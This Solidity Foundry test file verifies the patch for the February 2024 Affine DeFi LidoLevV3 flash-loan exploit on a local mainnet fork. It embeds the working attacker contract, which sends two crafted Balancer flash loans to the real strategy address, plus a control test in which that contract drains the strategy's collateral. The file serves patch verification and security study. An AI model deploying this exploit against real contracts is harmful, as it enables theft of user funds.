// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Affine DeFi LidoLevV3 exploit (Feb 2024).
//
// The fix (patch/fix.diff) is Affine's own commit 22076e4 ("Fix the upgrade bug in lev
// strategy"): `_flashLoan` is `nonReentrant` and `receiveFlashLoan` requires that guard to be
// entered, so the callback only runs for a flash loan the strategy started itself. `upgradeTo`
// goes through `_flashLoan`, and `_payDebtAndTransferCollateral` re-checks `newStrategy`.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the code the EVM Playground runs
// in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-02-AffineDeFi_exp --match-path test/AffineDeFi_patch.sol -vv

interface IERC20Min {
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface ILidoLevV3 {
    function vault() external view returns (address);
    function debtToken() external view returns (address);
    function upgradeTo(address newStrategy) external;
    function divest(uint256 amount) external returns (uint256);
}

address constant AETHWSTETH = 0x0B925eD163218f6662a35e0f0371Ac234f9E9371;
address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant LIDO_LEV_V3 = 0xcd6ca2f0d0c182C5049D9A1F65cDe51A706ae142;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

/// The DeFiHackLabs attack from test/AffineDeFi_exp.sol (run inline in its ExploitTest),
/// moved into its own contract so it can run against both versions.
contract AffineAttacker {
    function run() external {
        bytes memory userencodeData = abi.encode(1, address(this)); // LoanType.divest
        bytes memory userencodeData2 = abi.encode(2, address(this)); // LoanType.upgrade
        uint256[] memory amount = new uint256[](1);
        uint256[] memory amount2 = new uint256[](1);
        address[] memory token = new address[](1);

        token[0] = WETH;
        amount[0] = 318_973_831_042_619_036_856;
        amount2[0] = 0;
        IBalancerVault(BALANCER).flashLoan(LIDO_LEV_V3, token, amount, userencodeData);
        IBalancerVault(BALANCER).flashLoan(LIDO_LEV_V3, token, amount2, userencodeData2);
    }

    function createAaveDebt(uint256) external {
        // do nothing
    }
}

/// Stand-in successor strategy for the upgrade test: like LidoLevV3.createAaveDebt it sends the
/// requested WETH to the old strategy (here from its own balance instead of an Aave borrow).
contract MockNewStrategy {
    uint256 public debtCreated;

    function createAaveDebt(uint256 wethAmount) external {
        debtCreated = wethAmount;
        IERC20Min(WETH).transfer(msg.sender, wethAmount);
    }
}

contract AffineDeFiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcd6ca2f0d0c182c5049d9a1f65cde51a706ae142.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_132_935 - 1);
        vm.label(AETHWSTETH, "aEthwstETH");
        vm.label(BALANCER, "Balancer");
        vm.label(LIDO_LEV_V3, "LidoLevV3");
    }

    function _applyPatch() internal {
        vm.etch(LIDO_LEV_V3, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The local fork state (anvil_state.json) holds only the accounts the original attack
    /// touched, and the Affine vault is not one of them. The upgrade tests give it placeholder
    /// code and mock the two vault reads LidoLevV3 makes: `governance()` (onlyGovernance) and
    /// `strategies(candidate)` (_checkIfStrategy).
    address constant GOVERNANCE = address(0xA11CE);

    function _mockVault(address vault, address candidate, bool isActive) internal {
        if (vault.code.length == 0) vm.etch(vault, hex"00");
        vm.mockCall(vault, abi.encodeWithSignature("governance()"), abi.encode(GOVERNANCE));
        vm.mockCall(
            vault,
            abi.encodeWithSignature("strategies(address)", candidate),
            abi.encode(isActive, uint16(0), uint232(0))
        );
    }

    function _collateral() internal view returns (uint256) {
        return IERC20Min(AETHWSTETH).balanceOf(LIDO_LEV_V3);
    }

    function _debt() internal view returns (uint256) {
        return IERC20Min(ILidoLevV3(LIDO_LEV_V3).debtToken()).balanceOf(LIDO_LEV_V3);
    }

    /// Control: the unpatched strategy hands its collateral to the attacker.
    function test_vulnerable_exploitDrainsCollateral() public {
        uint256 collateralBefore = _collateral();
        AffineAttacker attacker = new AffineAttacker();
        attacker.run();
        uint256 stolen = IERC20Min(AETHWSTETH).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: strategy aEthwstETH before", collateralBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker aEthwstETH after", stolen, 18);
        emit log_named_decimal_uint("vulnerable: strategy aEthwstETH after", _collateral(), 18);
        assertGt(stolen, 33 ether, "attacker takes ~33.7 aEthwstETH");
        assertEq(_collateral(), 0, "strategy collateral emptied");
        assertEq(_debt(), 0, "strategy debt cleared");
    }

    /// The patched strategy: the same attack reverts in the first callback; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 collateralBefore = _collateral();
        uint256 debtBefore = _debt();
        AffineAttacker attacker = new AffineAttacker();

        vm.expectRevert(bytes("LLV3: Invalid FL origin"));
        attacker.run();

        emit log_named_decimal_uint("patched: strategy aEthwstETH", _collateral(), 18);
        emit log_named_decimal_uint("patched: strategy WETH debt", _debt(), 18);
        emit log_named_decimal_uint(
            "patched: attacker aEthwstETH", IERC20Min(AETHWSTETH).balanceOf(address(attacker)), 18
        );
        assertEq(IERC20Min(AETHWSTETH).balanceOf(address(attacker)), 0, "attacker gets nothing");
        assertEq(_collateral(), collateralBefore, "strategy keeps its collateral");
        assertEq(_debt(), debtBefore, "strategy debt untouched");
    }

    /// The patch keeps the vault's withdrawal path working: divest flash-loans through
    /// `_flashLoan`, so the guarded callback accepts it and the vault receives WETH.
    function test_patched_vaultDivestStillWorks() public {
        _applyPatch();
        address vault = ILidoLevV3(LIDO_LEV_V3).vault();
        uint256 vaultWethBefore = IERC20Min(WETH).balanceOf(vault);
        uint256 debtBefore = _debt();
        uint256 collateralBefore = _collateral();

        vm.prank(vault);
        ILidoLevV3(LIDO_LEV_V3).divest(10 ether);

        uint256 received = IERC20Min(WETH).balanceOf(vault) - vaultWethBefore;
        emit log_named_decimal_uint("patched divest: vault received WETH", received, 18);
        emit log_named_decimal_uint("patched divest: debt repaid", debtBefore - _debt(), 18);
        assertGt(received, 9.9 ether, "vault receives ~10 WETH");
        assertLe(received, 10 ether, "never more than requested");
        assertLt(_debt(), debtBefore, "debt reduced");
        assertLt(_collateral(), collateralBefore, "collateral reduced proportionally");

        // The guard is released after the loan: a second divest works too.
        vm.prank(vault);
        ILidoLevV3(LIDO_LEV_V3).divest(1 ether);
    }

    /// The patch keeps the governance upgrade working: `upgradeTo` now flash-loans through
    /// `_flashLoan`, the guarded callback accepts it, and the whole position moves to the new,
    /// vault-registered strategy, which takes over the debt.
    function test_patched_upgradeToRegisteredStrategyStillWorks() public {
        _applyPatch();
        address vault = ILidoLevV3(LIDO_LEV_V3).vault();
        uint256 debtBefore = _debt();
        uint256 collateralBefore = _collateral();

        MockNewStrategy newStrategy = new MockNewStrategy();
        _mockVault(vault, address(newStrategy), true); // the successor is a registered strategy
        // The successor's createAaveDebt hands the WETH back so the flash loan can be repaid.
        deal(WETH, address(newStrategy), debtBefore + 1 ether);
        // Make sure Balancer can lend the full debt.
        deal(WETH, BALANCER, IERC20Min(WETH).balanceOf(BALANCER) + debtBefore);

        vm.prank(GOVERNANCE);
        ILidoLevV3(LIDO_LEV_V3).upgradeTo(address(newStrategy));

        emit log_named_decimal_uint("patched upgrade: collateral moved", IERC20Min(AETHWSTETH).balanceOf(address(newStrategy)), 18);
        emit log_named_decimal_uint("patched upgrade: debt asked of new strategy", newStrategy.debtCreated(), 18);
        assertEq(_collateral(), 0, "old strategy hands over its collateral");
        assertEq(_debt(), 0, "old strategy repaid its debt");
        assertGe(IERC20Min(AETHWSTETH).balanceOf(address(newStrategy)), collateralBefore, "new strategy holds it");
        assertEq(newStrategy.debtCreated(), debtBefore, "new strategy asked to take over the same debt");
    }

    /// An upgrade to an address the vault does not list as a strategy is still refused.
    function test_patched_upgradeToUnregisteredStrategyReverts() public {
        _applyPatch();
        address vault = ILidoLevV3(LIDO_LEV_V3).vault();
        MockNewStrategy notAStrategy = new MockNewStrategy();
        _mockVault(vault, address(notAStrategy), false);
        vm.prank(GOVERNANCE);
        vm.expectRevert(abi.encodeWithSignature("NotAStrategy()"));
        ILidoLevV3(LIDO_LEV_V3).upgradeTo(address(notAStrategy));
    }
}
